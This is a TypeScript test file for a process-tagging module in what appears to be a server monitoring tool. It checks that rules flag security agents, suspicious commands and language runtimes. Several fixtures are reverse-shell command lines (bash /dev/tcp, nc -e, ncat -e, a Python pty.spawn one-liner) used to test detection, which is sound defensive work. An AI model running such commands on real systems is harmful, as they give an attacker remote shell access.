import assert from 'node:assert/strict';
import test from 'node:test';

import {
  DEFAULT_PROCESS_TAG_RULES,
  cloneDefaultProcessTagRules,
  compileProcessTagRules,
  formatProcessTagRuleLabel,
  isDefaultProcessTagRules,
  matchProcessTags,
  normalizeProcessTagRules,
  validateProcessTagPattern,
  type ProcessTagRule,
} from './processTagRules.ts';

test('default process tag rules match HIDS, suspicious, and common runtime command lines', () => {
  const compiled = compileProcessTagRules(DEFAULT_PROCESS_TAG_RULES);

  const hids = matchProcessTags(
    { name: 'AliYunDun', command: '/usr/local/aegis/aegis_client/aegis_12_34/AliYunDun' },
    compiled
  );
  assert.equal(hids[0]?.id, 'builtin-hids');
  assert.equal(hids[0]?.tone, 'danger');

  const suspicious = matchProcessTags(
    { name: 'bash', command: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' },
    compiled
  );
  assert.equal(suspicious[0]?.id, 'builtin-suspicious');
  assert.equal(suspicious[0]?.tone, 'warn');

  const ncReverseShell = matchProcessTags(
    { name: 'nc', command: 'nc -e /bin/sh 10.0.0.1 4444' },
    compiled
  );
  assert.equal(ncReverseShell[0]?.id, 'builtin-suspicious');

  const ncatReverseShell = matchProcessTags(
    { name: 'ncat', command: 'ncat -e /bin/bash 10.0.0.1 4444' },
    compiled
  );
  assert.equal(ncatReverseShell[0]?.id, 'builtin-suspicious');

  const fakeTranslate = (key: string) =>
    key === 'settings.proc_tags_builtin_suspicious' ? '可疑行为' : key;
  assert.equal(
    formatProcessTagRuleLabel(
      { id: 'builtin-suspicious', label: 'Suspicious', builtin: true },
      fakeTranslate as never
    ),
    '可疑行为'
  );
  assert.equal(
    formatProcessTagRuleLabel(
      { id: 'builtin-suspicious', label: 'Custom Suspicious', builtin: true },
      fakeTranslate as never
    ),
    'Custom Suspicious'
  );

  const javaProc = matchProcessTags(
    { name: 'java', command: '/usr/lib/jvm/java-17/bin/java -Xmx2g -jar app.jar' },
    compiled
  );
  assert.deepEqual(
    javaProc.map((r) => r.label),
    ['Java']
  );

  const nodeProc = matchProcessTags(
    { name: 'node', command: '/usr/local/bin/node server.js --port 3000' },
    compiled
  );
  assert.deepEqual(
    nodeProc.map((r) => r.label),
    ['Node.js']
  );

  const phpProc = matchProcessTags({ name: 'php-fpm', command: 'php-fpm: pool www' }, compiled);
  assert.deepEqual(
    phpProc.map((r) => r.label),
    ['PHP']
  );

  const pyProc = matchProcessTags(
    { name: 'python3.11', command: '/usr/bin/python3.11 -m gunicorn app:app' },
    compiled
  );
  assert.deepEqual(
    pyProc.map((r) => r.label),
    ['Python']
  );

  const dotnetProc = matchProcessTags(
    { name: 'dotnet', command: 'dotnet /srv/api/WebApp.dll' },
    compiled
  );
  assert.deepEqual(
    dotnetProc.map((r) => r.label),
    ['.NET']
  );

  const unrelated = matchProcessTags({ name: 'systemd', command: '/sbin/init' }, compiled);
  assert.deepEqual(unrelated, []);
});

test('multi-rule matches prioritize danger and warn tones ahead of runtime tags', () => {
  const compiled = compileProcessTagRules(DEFAULT_PROCESS_TAG_RULES);
  const matched = matchProcessTags(
    { name: 'python3', command: 'python3 -c "import socket,pty; pty.spawn(\'/bin/sh\')"' },
    compiled
  );
  assert.deepEqual(
    matched.map((r) => r.id),
    ['builtin-suspicious', 'builtin-python']
  );
});

test('validateProcessTagPattern rejects empty and invalid regexes and compile skips them safely', () => {
  assert.equal(validateProcessTagPattern('   ').valid, false);
  assert.equal(validateProcessTagPattern('[unclosed').valid, false);
  assert.equal(validateProcessTagPattern('nginx', true).valid, true);

  const mixed: ProcessTagRule[] = [
    {
      id: 'bad',
      label: 'Broken',
      pattern: '[unclosed',
      category: 'custom',
      tone: 'danger',
      caseSensitive: false,
      enabled: true,
    },
    {
      id: 'disabled',
      label: 'Disabled',
      pattern: 'nginx',
      category: 'custom',
      tone: 'info',
      caseSensitive: false,
      enabled: false,
    },
    {
      id: 'good',
      label: 'Nginx',
      pattern: 'nginx',
      category: 'custom',
      tone: 'success',
      caseSensitive: true,
      enabled: true,
    },
  ];
  const compiled = compileProcessTagRules(mixed);
  assert.equal(compiled.length, 1);
  assert.equal(compiled[0].rule.id, 'good');
  assert.equal(matchProcessTags({ name: 'NGINX', command: 'NGINX' }, compiled).length, 0);
  assert.equal(
    matchProcessTags({ name: 'nginx', command: 'nginx -g daemon off' }, compiled).length,
    1
  );
});

test('normalizeProcessTagRules preserves empty user arrays and defaults detect changes', () => {
  const defaults = cloneDefaultProcessTagRules();
  assert.equal(isDefaultProcessTagRules(defaults), true);

  defaults[0].enabled = false;
  assert.equal(isDefaultProcessTagRules(defaults), false);

  assert.deepEqual(normalizeProcessTagRules([]), []);
  assert.equal(normalizeProcessTagRules(null).length, DEFAULT_PROCESS_TAG_RULES.length);
});
